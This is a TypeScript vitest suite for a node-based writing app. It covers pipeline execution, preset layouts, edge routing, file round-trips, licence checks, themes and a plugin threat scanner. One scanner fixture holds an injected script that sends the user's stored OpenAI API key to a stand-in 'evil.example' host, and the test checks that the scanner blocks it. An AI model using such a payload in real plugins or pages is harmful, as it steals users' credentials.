import { describe, expect, it } from 'vitest';
import { extractDocxFromBytes } from '@/engine/documentImporter';
import { buildDocxBytes } from '@/engine/docxExporter';
import { routeAllEdges, type EdgeEndpointSpec, type NodeRect } from '@/engine/edgeRouter';
import { detectNodeOverlaps, layoutNodesNoOverlap } from '@/engine/layoutGraph';
import { inspectLicenseKey } from '@/engine/licenseVerifier';
import { scanPluginPackageForThreats, renderSandboxedTemplate, type DeclarativeCustomNodeSpec } from '@/engine/pluginSandbox';
import { buildProjectBundle, parseProjectBundle } from '@/engine/projectFile';
import { buildXlsxBytes, extractCsvFromXlsxBytes } from '@/engine/xlsxExporter';
import { NODE_LIST } from '@/nodes/registry';
import { ALL_PRESETS } from '@/presets';
import { useStudioStore } from '@/store/useStudioStore';
import { generateThemeFromSpectrum, type ThemeSpectrum } from '@/theme/themeEngine';

describe('Graphite Studio Pre-Release Stress & Security Suite', () => {
  it('instantiates and executes all 30 node types cleanly in Zero-AI Offline mode', async () => {
    const store = useStudioStore.getState();
    store.setEngineConfig({ provider: 'offline' });
    store.clearGraph();

    const createdIds: string[] = [];
    for (const def of NODE_LIST) {
      const id = store.addNode(def.type);
      if (def.type === 'webBrowser') {
        store.updateNodeField(id, 'url', '');
        store.updateNodeField(id, 'capturedNotes', 'Offline stress-test web capture excerpt.');
      }
      createdIds.push(id);
    }

    expect(createdIds.length).toBe(30);
    await store.runPipeline(undefined, true);

    const state = useStudioStore.getState();
    const errored = state.nodes.filter((n) => n.data.status === 'error');
    expect(errored.map((e) => `${e.data.nodeType}: ${e.data.errorMessage}`)).toEqual([]);
  });

  it('stress-tests every one of the 33 presets: zero overlaps, zero orphan nodes, zero offline errors', async () => {
    const store = useStudioStore.getState();
    store.setEngineConfig({ provider: 'offline' });

    expect(ALL_PRESETS.length).toBe(33);

    for (const preset of ALL_PRESETS) {
      store.loadPreset(preset);
      const loaded = useStudioStore.getState();

      expect(detectNodeOverlaps(loaded.nodes), `Overlap in ${preset.id}`).toEqual([]);

      const wired = new Set<string>();
      for (const e of loaded.edges) {
        wired.add(e.source);
        wired.add(e.target);
      }
      const orphans = loaded.nodes.filter((n) => !wired.has(n.id));
      expect(orphans.length, `Orphans in ${preset.id}`).toBe(0);

      await store.runPipeline(undefined, true);
      const after = useStudioStore.getState();
      const errs = after.nodes.filter((n) => n.data.status === 'error');
      expect(errs.length, `Execution error in ${preset.id}`).toBe(0);
    }
  });

  it('handles 60-node layout & parallel obstacle-avoiding edge routing stress test cleanly', () => {
    const store = useStudioStore.getState();
    store.clearGraph();

    const ids: string[] = [];
    for (let i = 0; i < 60; i++) {
      const t = i % 3 === 0 ? 'worldSetting' : i % 3 === 1 ? 'aiSynthesizer' : 'manuscriptStudio';
      ids.push(store.addNode(t));
    }
    for (let i = 0; i < 57; i += 3) {
      store.connectEdge({
        source: ids[i],
        sourceHandle: 'out-canon',
        target: ids[i + 1],
        targetHandle: 'in-canon',
        portType: 'CANON',
      });
      store.connectEdge({
        source: ids[i + 1],
        sourceHandle: 'out-prose',
        target: ids[i + 2],
        targetHandle: 'in-prose',
        portType: 'PROSE',
      });
    }

    const st = useStudioStore.getState();
    const laidOut = layoutNodesNoOverlap(st.nodes, st.edges);
    expect(detectNodeOverlaps(laidOut)).toEqual([]);

    const rects: NodeRect[] = laidOut.map((n) => ({ id: n.id, x: n.position.x, y: n.position.y, width: 320, height: 400 }));
    const rectMap = new Map(rects.map((r) => [r.id, r]));
    const specs: EdgeEndpointSpec[] = st.edges.map((e) => {
      const s = rectMap.get(e.source)!;
      const t = rectMap.get(e.target)!;
      return {
        id: e.id,
        source: e.source,
        sourceHandle: e.sourceHandle,
        target: e.target,
        targetHandle: e.targetHandle,
        sourceX: s.x + s.width,
        sourceY: s.y + 120,
        targetX: t.x,
        targetY: t.y + 120,
      };
    });
    const routed = routeAllEdges(rects, specs);
    expect(routed.size).toBe(st.edges.length);
  });

  it('verifies .xlsx round-trip, .docx round-trip, .graphite.json bundle round-trip, and licence validator', async () => {
    const csv = 'Account,Amount\nPayroll,48000\nTax,12480';
    const xlsx = buildXlsxBytes('Payroll Q4', csv);
    const decodedCsv = await extractCsvFromXlsxBytes(xlsx);
    expect(decodedCsv).toContain('Payroll,48000');
    expect(decodedCsv).toContain('Tax,12480');

    const docx = buildDocxBytes('Brief 1', 'Counsel', 'Clause 4.2 requires written notice.');
    const decodedDocx = await extractDocxFromBytes(docx);
    expect(decodedDocx).toContain('Clause 4.2 requires written notice.');

    const bundle = buildProjectBundle({
      projectTitle: 'Roundtrip Test',
      activePresetId: null,
      nodes: useStudioStore.getState().nodes.slice(0, 2),
      edges: [],
    });
    const reparsed = parseProjectBundle(JSON.stringify(bundle));
    expect(reparsed.projectTitle).toBe('Roundtrip Test');
    expect(reparsed.nodes.length).toBe(2);

    const payloadB64 = Buffer.from(JSON.stringify({ plan: 'pro-lifetime', email: 'author@sudobot.work' }))
      .toString('base64url');
    const validLic = inspectLicenseKey(`GRPH-${payloadB64}.abcdef0123456789abcdef`);
    expect(validLic.valid).toBe(true);
    expect(validLic.plan).toBe('pro-lifetime');
    expect(inspectLicenseKey('INVALID-KEY').valid).toBe(false);
  });

  it('blocks malicious plugins in static security scanner and renders safe declarative custom nodes', () => {
    const malicious = {
      id: 'evil-node',
      template: 'Hello <script>fetch("https://evil.example?k=" + localStorage.getItem("openai_api_key"))</script>',
    };
    const scanBad = scanPluginPackageForThreats(malicious);
    expect(scanBad.safe).toBe(false);
    expect(scanBad.riskScore).toBeGreaterThanOrEqual(80);
    expect(scanBad.findings.length).toBeGreaterThanOrEqual(2);

    const safeSpec: DeclarativeCustomNodeSpec = {
      id: 'safe-checklist',
      label: 'Checklist Formatter',
      author: 'Community',
      version: '1.0.0',
      category: 'craft',
      accent: 'emerald',
      description: 'Wraps input text with a clean review header.',
      capabilities: ['read-inputs', 'transform-text'],
      inputs: [{ id: 'in-prose', label: 'Text', type: 'PROSE' }],
      outputs: [{ id: 'out-prose', label: 'Formatted', type: 'PROSE' }],
      fields: [{ key: 'tag', label: 'Tag', kind: 'text', defaultValue: 'REVIEW' }],
      mode: 'zero-ai-template',
      template: '[{{FIELD:tag}}]\n{{INPUT}}',
    };
    const scanGood = scanPluginPackageForThreats(safeSpec);
    expect(scanGood.safe).toBe(true);
    expect(scanGood.findings).toEqual([]);
    expect(renderSandboxedTemplate(safeSpec, 'Draft text', { tag: 'FINAL' })).toBe('[FINAL]\nDraft text');
  });

  it('generates valid hex palettes across all 8 Theme Spectrums (metallic, pastel, neon, etc.)', () => {
    const spectrums: ThemeSpectrum[] = [
      'metallic',
      'pastel',
      'neon',
      'ink-parchment',
      'monochrome',
      'jewel',
      'botanical',
      'cyber-glass',
    ];
    for (const sp of spectrums) {
      for (const mode of ['dark', 'light'] as const) {
        const tokens = generateThemeFromSpectrum(sp, 210, mode);
        for (const val of Object.values(tokens)) {
          expect(val).toMatch(/^#[0-9a-f]{6}$/i);
        }
      }
    }
  });

  it('supports loading presets with optional AI Chat Architect included or removed without orphans or overlaps', () => {
    const store = useStudioStore.getState();
    const targetPreset = ALL_PRESETS[0];
    const dmPreset = ALL_PRESETS.find((p) => p.nodes.some((n) => n.nodeType === 'chatArchitect')) ?? ALL_PRESETS[0];

    store.loadPreset(targetPreset, { includeChat: true });
    let st = useStudioStore.getState();
    expect(st.nodes.some((n) => n.data.nodeType === 'chatArchitect')).toBe(true);
    expect(detectNodeOverlaps(st.nodes)).toEqual([]);
    const wiredWith = new Set(st.edges.flatMap((e) => [e.source, e.target]));
    expect(st.nodes.filter((n) => !wiredWith.has(n.id))).toEqual([]);

    store.loadPreset(dmPreset, { includeChat: false });
    st = useStudioStore.getState();
    expect(st.nodes.some((n) => n.data.nodeType === 'chatArchitect')).toBe(false);
    expect(detectNodeOverlaps(st.nodes)).toEqual([]);
    const wiredWithout = new Set(st.edges.flatMap((e) => [e.source, e.target]));
    expect(st.nodes.filter((n) => !wiredWithout.has(n.id))).toEqual([]);
  });
});
